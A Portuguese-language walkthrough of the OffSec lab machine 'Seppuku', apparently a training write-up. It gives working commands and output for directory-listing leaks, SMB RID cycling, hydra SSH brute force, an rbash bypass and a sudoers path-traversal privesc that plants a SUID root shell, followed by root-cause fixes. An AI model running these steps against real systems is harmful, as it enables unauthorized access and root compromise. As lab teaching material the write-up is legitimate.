---
tags: [pentest, ctf, writeup, "OffSec-style", "samba-web-leak"]
alvo: "192.168.240.90"
hostname: "seppuku"
plataforma: "OffSec"
servico: "apache-open-directory + sudo-path-traversal"
cve: ""
nivel: "Medium"
status: "rooted"
data: "2026-08-18"
atacante_ip: "192.168.45.183"
---

# Walkthrough — Seppuku (192.168.240.90)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `nmap_full.txt`, `password.lst` (wordlist custom baixada do alvo), `tanto_id_rsa` (chave privada vazada em `/keys/private`, usada para foothold), `cgi_bin_bin.sh` (script plantado em `~/.cgi_bin/bin` para o privesc).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Alternativa visual com Burp Suite](#alternativa-visual-com-burp-suite)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → Apache 7601 com directory listing aberto
  → Enum web → /secret/ (password.lst, passwd.bak, shadow.bak) + /keys/private (chave RSA sem senha)
    → RID brute via rpcclient (SID S-1-22-1) → usuários reais: seppuku, samurai, tanto
      → Hydra SSH (seppuku + password.lst) → seppuku:eeyoree
      → Chave RSA vazada → SSH direto como tanto (rbash)
        → /home/seppuku/.passwd (mundo-legível) → senha do samurai
          → Privesc (sudo NOPASSWD com path traversal "../" para dentro do home de outro usuário) → root
```

**Resumo executivo:** a máquina ensina que directory listing aberto num vhost secundário pode vazar credenciais e até uma chave SSH inteira, e que uma regra de `sudoers` com `../` no caminho pode ser sequestrada plantando o "binário" alvo dentro do home de qualquer usuário comprometido que tenha permissão de escrita ali. Foothold veio do vazamento web (chave RSA + `.passwd` legível); privesc veio de abuso de path traversal em `sudo -l`.

---

## Como pensar neste alvo

- **Observação inicial:** porta 80 (nginx) exige HTTP Basic Auth sem pista de credencial; mas há **três** outros servidores web (7080 LiteSpeed/HTTPS, 7601 Apache, 8088 LiteSpeed) todos anunciando o mesmo título "Seppuku" — sugeriu vhosts/instâncias espelhadas do mesmo conteúdo, valendo a pena checar cada uma.
- **Restrição:** a porta 80 estava bloqueada por auth; sem credenciais válidas, não dava pra avançar por ali. SMB (139/445) só tinha `print$` e `IPC$`, sem shares de dados.
- **Pergunta ofensiva:** "se a 80 está trancada, os outros três web servers (7080/7601/8088) espelham o mesmo conteúdo com listagem de diretório aberta?"
- **Hipótese:** directory listing do Apache (7601) podia estar habilitado por não ter `index.html`/`.htaccess` em subpastas específicas.
- **Teste → resultado:** `curl` direto em `/secret/`, `/keys/`, `/production/`, `/ckeditor/`, `/database/`, `/stg/` confirmou listagem aberta em `/secret/` e `/keys/` — achei uma wordlist de senhas customizada, backups de `passwd`/`shadow` (isca, sem os usuários reais) e uma chave RSA privada sem passphrase.
- **Pergunta ofensiva 2:** "quem são os usuários reais do sistema, já que `passwd.bak` só lista um usuário decoy (`rabbit-hole`)?"
- **Hipótese 2:** Samba geralmente mapeia usuários Unix locais no range de SID `S-1-22-1-<uid>`; RID cycling manual nesse range seria mais rápido que esperar o `enum4linux -a` completo (que travava em SIDs `BUILTIN` genéricos).
- **Teste → resultado:** `rpcclient -c "lookupsids S-1-22-1-<uid>"` em loop revelou `seppuku`, `samurai`, `tanto` — os UIDs 1000-1002 reais.

---

## Conceitos para iniciante total

### Directory listing (Indexação de diretório) aberta

- **O que é:** quando um servidor web (Apache, nginx) não tem um arquivo `index.html`/`index.php` numa pasta e a diretiva `Options +Indexes` está ativa, ele gera automaticamente uma página listando todo o conteúdo da pasta.
- **Por que o bug existe:** é um comportamento padrão do Apache (`Indexes` costuma vir habilitado por default em muitas instalações), e quem publica o site esquece de desabilitar ou de proteger pastas que não deveriam estar acessíveis (`/secret/`, `/keys/`).
- **Efeito prático:** qualquer arquivo dentro daquela pasta pode ser baixado por qualquer visitante, mesmo sem link algum apontando pra ele — só é preciso adivinhar/enumerar o nome da pasta.
- **Analogia:** é como uma prateleira de arquivos numa sala "trancada" onde a porta na verdade está destrancada e tem uma placa dizendo o que tem lá dentro.

### RID cycling / SID S-1-22-1 (enumeração de usuários via Samba)

- **O que é:** todo objeto num domínio Windows/Samba tem um SID (Security Identifier) terminando num número chamado RID. No Samba, usuários Unix locais (não-domínio) recebem SIDs no formato `S-1-22-1-<UID>`.
- **Por que o bug existe:** o serviço SMB permite consultas anônimas (`lookupsids`) que traduzem SID → nome de usuário, mesmo sem autenticação (`Null Auth: True`), porque o Samba está configurado sem restringir enumeração RPC anônima.
- **Efeito prático:** um atacante sem nenhuma credencial consegue montar a lista real de contas do sistema, essencial para depois atacar SSH/login com essas contas.
- **Analogia:** é como perguntar educadamente "quem é o dono do crachá número 1001?" numa portaria que responde a qualquer um, sem checar se você tem autorização pra perguntar.

### Path traversal em regra de `sudoers` (privesc via `../`)

- **O que é:** uma entrada em `/etc/sudoers` que autoriza um usuário a rodar, sem senha, um comando cujo caminho contém sequências `../` (sobe diretórios).
- **Por que o bug existe:** `sudo` não normaliza nem valida que o caminho final, após resolver os `../`, ainda está dentro de uma pasta "segura" (tipicamente `/usr/bin` ou similar). Ele simplesmente executa o caminho literal como root.
- **Efeito prático:** se o caminho resolvido cai dentro do home de outro usuário (ou qualquer pasta gravável por alguém que o atacante já controla), esse atacante pode **plantar o próprio binário** ali — e o `sudo` vai rodá-lo como root sem pedir senha.
- **Analogia:** é como uma porta VIP que deixa passar "o carro estacionado na vaga 42" sem checar que a vaga 42, depois de várias curvas erradas no mapa, na verdade é a garagem de outra pessoa qualquer.

---

## Pré-requisitos

| Item | Valor / Comando de verificação |
|---|---|
| IP do alvo | `192.168.240.90` |
| IP do atacante (tun0) | `ip addr show tun0 \| grep "inet "` → `192.168.45.183` |
| Hostname (se houver) | `seppuku` (não foi necessário `/etc/hosts`, acesso direto por IP) |
| Ferramentas usadas | `nmap, curl, wget, rpcclient, hydra, ssh, sshpass, gobuster, enum4linux, nxc` |
| Wordlists | `password.lst` (custom, baixada de `/secret/` no próprio alvo) |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** descobrir a superfície de ataque — quais portas respondem.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.240.90
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65535 portas | Não perder serviço em porta alta |
| `--open` | Mostra só portas abertas | Reduz ruído da saída |
| `-T5` | Timing mais agressivo | Lab controlado, prioriza velocidade |
| `--min-rate=5000` | ≥5000 pacotes/s | Acelera o scan |
| `-Pn` | Pula descoberta por ping | Host pode bloquear ICMP |
| `-n` | Não resolve DNS | Evita atraso de resolução |

**Saída obtida:**

```
PORT     STATE SERVICE
21/tcp   open  ftp
22/tcp   open  ssh
80/tcp   open  http
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
7080/tcp open  empowerid
7601/tcp open  unknown
8088/tcp open  radan-http
```

**O que observar:** sete portas — FTP, SSH, HTTP "trancado" na 80, Samba (139/445), e **três** web servers extras (7080, 7601, 8088) — incomum, sugere que os serviços de gestão/staging ficam fora da 80.

**Decisão tomada:** seguir para etapa 2 com as portas reais: `21,22,80,139,445,7080,7601,8088`.

### Etapa 2 — Versões e scripts nas portas encontradas

```bash
nmap -p21,22,80,139,445,7080,7601,8088 -sC -sV -oN /tmp/nmap_192.168.240.90.txt 192.168.240.90
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p<PORTAS_REAIS>` | Alvo só nas portas achadas | Foco, não re-scan geral |
| `-sC` | Scripts NSE padrão | Enumeração automática (titles, headers) |
| `-sV` | Detecta versão do serviço | Versão exata → CVE certo |
| `-oN arquivo` | Salva saída normal | Registro para o writeup |

**Saída obtida** (íntegra em [`Artefatos/nmap_full.txt`](Artefatos/nmap_full.txt)):

```
21/tcp   open  ftp           vsftpd 3.0.3
22/tcp   open  ssh           OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
80/tcp   open  http          nginx 1.14.2
|_http-title: 401 Authorization Required
|_  Basic realm=Restricted Content
139/tcp  open  netbios-ssn   Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp  open  netbios-ssn   Samba smbd 4.9.5-Debian (workgroup: WORKGROUP)
7080/tcp open  ssl/empowerid LiteSpeed
|_http-title: Did not follow redirect to https://192.168.240.90:7080/
| ssl-cert: Subject: commonName=seppuku/organizationName=LiteSpeedCommunity/...
7601/tcp open  http          Apache httpd 2.4.38 ((Debian))
|_http-title: Seppuku
8088/tcp open  http          LiteSpeed httpd
|_http-title: Seppuku
Service Info: Host: SEPPUKU; OSs: Unix, Linux

Host script results:
| smb-os-discovery:
|   OS: Windows 6.1 (Samba 4.9.5-Debian)
|   Computer name: seppuku
|_  FQDN: seppuku
| smb-security-mode:
|   account_used: guest
|_  message_signing: disabled (dangerous, but default)
```

**O que observar:**
- `http-title` → hostname/branding "Seppuku" repetido em 7601 e 8088 (mesmo conteúdo espelhado)
- `ssl-cert` (7080) → `commonName=seppuku` confirma hostname
- Samba com `message_signing: disabled` e `Null Auth` habilitado → enumeração anônima possível

**Decisão tomada:** priorizar 7601 (Apache puro, sem TLS, mais fácil de enumerar) e checar SMB null session em paralelo.

---

## Fase 2 — Enumeração Web/Serviço

**Hipótese/Objetivo:** encontrar credenciais/arquivos sensíveis expostos via directory listing, já que a porta 80 está trancada por Basic Auth.

**Checagem inicial de cabeçalhos e fingerprint:**

```bash
curl -sI http://192.168.240.90
whatweb http://192.168.240.90:7601
```

**Saída obtida:**

```
HTTP/1.1 401 Unauthorized
Server: nginx/1.14.2
WWW-Authenticate: Basic realm="Restricted Content"

--- whatweb 7601 ---
http://192.168.240.90:7601 [200 OK] Apache[2.4.38], HTTPServer[Debian Linux][Apache/2.4.38 (Debian)], Title[Seppuku]
```

**SMB null session (paralelo, custo baixo):**

```bash
smbclient -L //192.168.240.90 -N
```

```
Sharename       Type      Comment
---------       ----      -------
print$          Disk      Printer Drivers
IPC$            IPC       IPC Service (Samba 4.9.5-Debian)
```

Nenhum share de dados — sem vetor direto por aí, mas o **Null Auth** habilitado (confirmado depois via `nxc smb ... --rid-brute` → `Null Auth: True`) foi reaproveitado para enumerar usuários (ver adiante).

**Diretórios conhecidos direto por `curl`** (sem esperar ferox completo — custo zero, tentativa dirigida):

```bash
for d in secret keys production ckeditor database stg; do
  curl -s http://192.168.240.90:7601/$d/
done
```

| Diretório | Resultado |
|---|---|
| `/secret/` | **Listagem aberta**: `hostname`, `jack.jpg`, `passwd.bak`, `password.lst`, `shadow.bak` |
| `/keys/` | **Listagem aberta**: `private`, `private.bak` (chave RSA) |
| `/production/` | Landing page Bootstrap genérica (template comercial), sem valor |
| `/ckeditor/` | Sample page do CKEditor 4, sem valor |
| `/database/` | Listagem vazia |
| `/stg/` | Listagem vazia (só detectado depois via gobuster, ver abaixo) |

**gobuster complementar** (rodado em paralelo, confirmação de que não faltava mais nada óbvio):

```bash
gobuster dir -u http://192.168.240.90:7601/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 60
```

```
stg    (Status: 301) [Size: 321] [--> http://192.168.240.90:7601/stg/]
```

**Download dos arquivos sensíveis:**

```bash
wget http://192.168.240.90:7601/secret/password.lst
wget http://192.168.240.90:7601/secret/passwd.bak
wget http://192.168.240.90:7601/secret/shadow.bak
wget http://192.168.240.90:7601/keys/private
```

`passwd.bak`/`shadow.bak` só continham um usuário não-padrão (`rabbit-hole`) — isca, nenhum dos usuários reais do sistema aparece ali. `password.lst` é uma wordlist customizada com 93 senhas comuns (salva em [`Artefatos/password.lst`](Artefatos/password.lst)). `private` é uma chave RSA privada completa, sem passphrase (salva em [`Artefatos/tanto_id_rsa`](Artefatos/tanto_id_rsa)).

**Decisão tomada:** os usuários reais não vieram do `passwd.bak` — preciso descobri-los por outro canal antes de usar `password.lst`/`private` contra SSH.

**Enumeração de usuários reais (SMB, SID `S-1-22-1`):**

`enum4linux -a` estava demorando (ficou preso enumerando SIDs `BUILTIN` genéricos via `S-1-5-32`). RID cycling manual e direto no range de usuários Unix foi mais rápido:

```bash
for i in $(seq 1000 1050); do
  rpcclient -U "" -N 192.168.240.90 -c "lookupsids S-1-22-1-$i" 2>/dev/null
done | grep -v '\*\*\*'
```

**Saída obtida:**

```
S-1-22-1-1000 Unix User\seppuku (1)
S-1-22-1-1001 Unix User\samurai (1)
S-1-22-1-1002 Unix User\tanto (1)
S-1-22-1-1003 Unix User\1003 (1)
...
```

**Decisão tomada:** usuários reais confirmados — `seppuku`, `samurai`, `tanto`. Testar `password.lst` contra SSH com esses nomes, e testar a chave RSA vazada contra os três.

---

## Fase 3 — Exploração / Foothold

### Bruteforce SSH (hydra, wordlist obtida do próprio alvo)

**Hipótese/Objetivo:** a `password.lst` vazada em `/secret/` provavelmente pertence a um dos usuários reais recém-descobertos.

```bash
hydra -l seppuku -P password.lst 192.168.240.90 ssh
```

| Flag | O que faz |
|---|---|
| `-l seppuku` | Usuário fixo (já confirmado via RID cycling) |
| `-P password.lst` | Wordlist de senhas — a mesma vazada pelo alvo |
| `ssh` | Módulo SSH |

**Saída obtida:**

```
[22][ssh] host: 192.168.240.90   login: seppuku   password: eeyoree
1 of 1 target successfully completed, 1 valid password found
```

**Decisão tomada:** credencial válida `seppuku:eeyoree` confirmada. Em paralelo, testar a chave RSA vazada contra os três usuários conhecidos — pode dar acesso mais direto.

### Teste da chave RSA vazada contra os usuários conhecidos

```bash
chmod 600 private
for u in root seppuku samurai tanto; do
  ssh -i private -o StrictHostKeyChecking=no $u@192.168.240.90 "id; hostname"
done
```

**Saída obtida:**

```
=== root ===    Permission denied (publickey,password).
=== seppuku === Permission denied (publickey,password).
=== samurai === Permission denied (publickey,password).
=== tanto ===
uid=1002(tanto) gid=1003(tanto) groups=1003(tanto)
seppuku
```

**Explicação do argumento passado:** a chave `private` baixada de `/keys/` era, na verdade, a chave privada do usuário `tanto` — vazada por engano no mesmo diretório indexado. Isso deu acesso SSH direto, sem precisar da senha `seppuku:eeyoree` para o primeiro salto (mas a senha do `seppuku` ainda foi usada depois, ver Fase 4).

**Decisão tomada:** shell obtido diretamente como `tanto` via chave — mais rápido que logar como `seppuku` e pivotar. Notei que o shell de `tanto` é `rbash` (restrito) — precisa de técnica de escape antes de enumerar.

---

## Fase 4 — Pós-exploração

**Shell restrito (`rbash`) — bypass:**

`rbash` bloqueia comandos que contenham `/` no nome digitado no prompt interativo, mas comandos passados via `ssh usuario@host "comando"` são executados por um subshell não-interativo; chamar o binário **sem** caminho absoluto (confiando no `$PATH`) contorna a restrição:

```bash
# Isso FALHA (rbash bloqueia "/" no nome do comando):
ssh -i private tanto@192.168.240.90 "/bin/bash -c 'id'"
# rbash: /bin/bash: restricted: cannot specify `/' in command names

# Isso FUNCIONA (sem caminho absoluto, resolvido via $PATH):
ssh -i private tanto@192.168.240.90 "bash -c 'id'"
```

**Reconhecimento imediato como tanto:**

```bash
ssh -i private tanto@192.168.240.90 "bash -c 'id; find / -iname \"*flag*\" -o -iname \"local.txt\" 2>/dev/null'"
```

**Saída obtida:**

```
uid=1002(tanto) gid=1003(tanto) groups=1003(tanto)
...
/home/seppuku/local.txt
```

**Flag de usuário** (dentro do home de `seppuku`, legível por `tanto`):

```bash
ssh -i private tanto@192.168.240.90 "bash -c 'cat /home/seppuku/local.txt'"
```

```
e8d17ad53b6b95a5bba08fd97a88c70b
```

**Arquivo extra encontrado no mesmo `ls -la /home/seppuku/`:** `.passwd`, dono `root`, permissão `-rw-r--r--` (mundo-legível):

```bash
ssh -i private tanto@192.168.240.90 "bash -c 'cat /home/seppuku/.passwd'"
```

```
12345685213456!@!@A
```

**O que observar:** essa não é a senha de `seppuku` (já tínhamos `eeyoree`) — era um "bilhete" deixado por root, provavelmente a senha de outro usuário (`samurai`, ainda não testado).

**Decisão tomada:** testar `12345685213456!@!@A` como senha de `samurai` via SSH direto.

---

## Fase 5 — Escalação de Privilégios

> **Regra de ouro:** primeiro check é sempre `sudo -l`.

**Login como samurai com a senha encontrada:**

```bash
sshpass -p '12345685213456!@!@A' ssh samurai@192.168.240.90 "id; sudo -l"
```

**Saída obtida:**

```
uid=1001(samurai) gid=1002(samurai) groups=1002(samurai)
Matching Defaults entries for samurai on seppuku:
    env_reset, mail_badpass, secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin

User samurai may run the following commands on seppuku:
    (ALL) NOPASSWD: /../../../../../../home/tanto/.cgi_bin/bin /tmp/*
```

**Vetor de privesc identificado:** a regra `sudoers` autoriza, sem senha, rodar o caminho literal `/../../../../../../home/tanto/.cgi_bin/bin` — que, depois de resolver os `../` (voltando até `/` e descendo de novo), aponta para `/home/tanto/.cgi_bin/bin`. Esse caminho fica **dentro do home de `tanto`**, usuário que eu já controlo via chave SSH. `sudo` não valida que o caminho final ainda está numa pasta "de sistema" — ele confia no match literal da regra e executa o resultado como root.

**GTFOBins:** não aplicável (não é um binário LOLBin conhecido — é um path traversal de sudoers custom desta máquina).

**Plantando o binário como `tanto`** (usuário que já controlo, com permissão de escrita no próprio home):

```bash
ssh -i private tanto@192.168.240.90 "bash -c '
mkdir -p ~/.cgi_bin
cat > ~/.cgi_bin/bin << SCRIPT
#!/bin/bash
cp /bin/bash /var/tmp/rootbash
chmod 4777 /var/tmp/rootbash
SCRIPT
chmod 777 -R ~/.cgi_bin
chmod +x ~/.cgi_bin/bin
'"
```

Script completo salvo em [`Artefatos/cgi_bin_bin.sh`](Artefatos/cgi_bin_bin.sh).

**Disparando via `sudo` como samurai:**

```bash
sshpass -p '12345685213456!@!@A' ssh samurai@192.168.240.90 "bash -c '
sudo /../../../../../../home/tanto/.cgi_bin/bin /tmp/x
/var/tmp/rootbash -p -c \"id\"
'"
```

**Saída obtida:**

```
-rwsrwxrwx 1 root root 1168776 Aug 18 19:21 /var/tmp/rootbash
uid=1001(samurai) gid=1002(samurai) euid=0(root) groups=1002(samurai)
```

`euid=0(root)` confirma escalação bem-sucedida — o `sudo` executou o script como root, que copiou `/bin/bash` para `/var/tmp/rootbash` já com o bit SUID (`chmod 4777`), permitindo shell root persistente via `/var/tmp/rootbash -p`.

**Flags de root:**

```bash
/var/tmp/rootbash -p -c "cat /root/root.txt; cat /root/proof.txt"
```

```
[ROOT.TXT]  Your flag is in another file...
[PROOF.TXT] c2ec2a9c5f23b3534014ad10abfe5434
```

`/root/root.txt` era um arquivo isca — a flag real de root estava em `/root/proof.txt`.

---

## Alternativa visual com Burp Suite

**Não executado nesta máquina — alternativa didática.**

Toda a exploração foi via `curl`/SSH direto (sem formulário HTTP interativo relevante). Se fosse repetir a etapa de descoberta dos diretórios abertos via Burp:

**🖥️ Na interface (jeito humano):**
1. Configurar Firefox para proxy `127.0.0.1:8080`
2. Navegar manualmente para `http://192.168.240.90:7601/secret/`
3. Repetir para `/keys/`, `/production/`, `/database/`, `/stg/`
4. Observar no Proxy → HTTP History os `200 OK` com `Content-Type: text/html` de listagem de diretório

**🤖 Como eu fiz (equivalente headless):**

```bash
for d in secret keys production ckeditor database stg; do curl -s http://192.168.240.90:7601/$d/; done
```

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| `enum4linux -a` travado sem terminar | RID cycling percorrendo SIDs `BUILTIN` (`S-1-5-32`) genéricos antes de chegar nos usuários reais | Troquei para `rpcclient -c "lookupsids S-1-22-1-<uid>"` em loop direto no range de usuários Unix — muito mais rápido |
| `nxc smb --rid-brute` retornou `RPC lookup failed: RPC method not implemented` | Samba nesta versão não suporta o método RPC que o NetExec tenta primeiro | Caí para `rpcclient` manual, que usa `lookupsids` puro |
| `ssh -i private "/bin/bash -c '...'"` bloqueado | Shell de login de `tanto` é `rbash`, que proíbe `/` no nome do comando | Chamei `bash` sem caminho absoluto, resolvido via `$PATH` — `rbash` não filtra isso |
| `sudo -l` como `tanto` pedindo senha interativa (`ssh -tt`) travou a sessão | Comando `sudo -l` sem `NOPASSWD` para `tanto`, e não temos a senha dele | Abandonei essa via — não era necessária, pois `samurai` (já obtido por outro caminho) tinha a regra `NOPASSWD` relevante |
| `passwd.bak`/`shadow.bak` do `/secret/` pareciam promissores mas não bateram com usuários reais | Eram arquivos isca contendo só o usuário decoy `rabbit-hole` | Ignorei e segui para RID cycling via SMB para achar os usuários de verdade |
| `/root/root.txt` não continha a flag esperada | Arquivo isca clássico deste tipo de box (padrão OffSec) | Sempre ler o conteúdo de todo candidato a flag, não confiar no nome — a real estava em `/root/proof.txt` |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| Directory listing aberto em `/secret/` e `/keys/` (Apache 7601) | `Options +Indexes` habilitado e pastas sensíveis publicadas dentro do webroot sem controle de acesso | Desabilitar `Indexes` globalmente (`Options -Indexes`), remover credenciais/chaves do webroot, mover para fora de `DocumentRoot` |
| Chave SSH privada de `tanto` acessível via HTTP sem senha | Chave de deploy/backup deixada dentro do webroot por engano | Nunca versionar/publicar chaves privadas; rotacionar a chave comprometida imediatamente |
| `/home/seppuku/.passwd` mundo-legível contendo a senha de `samurai` | Arquivo de anotação/backup criado por root com permissão incorreta (644 em vez de 600, ou fora do home de root) | Restringir permissão para `600` e dono correto; não versionar senhas em texto puro em lugar nenhum |
| SMB permite `lookupsids` anônimo (Null Auth) revelando usuários reais | Configuração padrão do Samba sem `restrict anonymous` | Definir `restrict anonymous = 2` em `smb.conf`, desabilitar sessões nulas |
| `sudoers` com regra usando caminho relativo/`../` (`/../../../../../../home/tanto/.cgi_bin/bin`) | `sudo` executa o caminho literal resolvido sem validar que a pasta final é confiável, e a regra aponta para dentro do home de outro usuário não-privilegiado | Nunca referenciar caminhos fora de diretórios administrados por root (`/usr/local/bin`, etc.) em regras `NOPASSWD`; usar caminhos absolutos canônicos sem `../` e binários com dono/grupo `root:root`, permissão `750` |

---

## Glossário

- **Directory listing (Indexação de diretório)** — página autogerada pelo servidor web mostrando o conteúdo de uma pasta sem `index.html`.
- **RID (Relative Identifier)** — a parte final de um SID que identifica um objeto específico dentro do domínio/sistema.
- **SID (Security Identifier)** — identificador único de conta/grupo usado por Windows/Samba.
- **RID cycling** — técnica de enumerar contas testando SIDs sequenciais contra o serviço de tradução SID↔nome.
- **Null session / Null Auth** — conexão SMB autenticada com usuário e senha vazios, permitindo certas consultas anônimas.
- **rbash (restricted bash)** — variante do bash que bloqueia `cd`, redirecionamentos e comandos com `/` no nome, usada para limitar o que um usuário pode fazer.
- **Path traversal (`../`)** — técnica de usar `../` num caminho para "subir" diretórios e acessar/apontar para locais fora do esperado.
- **sudoers / NOPASSWD** — arquivo de configuração do `sudo`; a flag `NOPASSWD` permite rodar o comando listado como root sem pedir senha.
- **SUID (Set User ID)** — bit que faz um binário executar com as permissões do dono do arquivo (aqui usado para tornar `/var/tmp/rootbash` executável como root por qualquer um).
- **CVE** — Common Vulnerabilities and Exposures; identificador público de uma falha conhecida (não aplicável aqui — vetor é erro de configuração, não CVE).
- **GTFOBins** — catálogo de binários Unix abusáveis para escapar restrições (https://gtfobins.github.io) — não usado nesta máquina.
- **Reverse shell** — o alvo conecta de volta ao atacante, dando shell — não usado nesta máquina (acesso foi via SSH direto com credenciais/chave obtidas).

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] Cabeçalhos HTTP + whatweb antes de qualquer ferox
- [x] Diretórios sensíveis checados manualmente antes de gobuster completo
- [x] Usuários reais confirmados (RID cycling) antes de brute-force de senha
- [x] Vetor de privesc confirmado via `sudo -l` (não assumido)
- [x] `sudo -l` como primeiro check pós-shell (em samurai)
- [x] Flags localizadas por `find`, conteúdo lido (não confiar no nome — `root.txt` era isca)
- [x] Artefatos criados salvos em `Artefatos/`
- [x] Todo IP/porta com comando de origem mostrado

---

## Cadeia de exploração resumida

```
nmap portas → nmap versões
  → curl em /secret/ e /keys/ (Apache 7601) → password.lst + chave RSA vazados
    → rpcclient lookupsids S-1-22-1-<uid> → usuários reais: seppuku, samurai, tanto
      → hydra -l seppuku -P password.lst → seppuku:eeyoree (credencial válida)
      → chave RSA vazada → SSH direto como tanto (rbash, bypass sem "/")
        → /home/seppuku/.passwd (644, root-owned) → senha de samurai
          → sudo -l como samurai → NOPASSWD com "../" apontando pro home de tanto
            → planta script SUID em ~/.cgi_bin/bin (como tanto) → sudo dispara como root
              → /var/tmp/rootbash -p → root
```
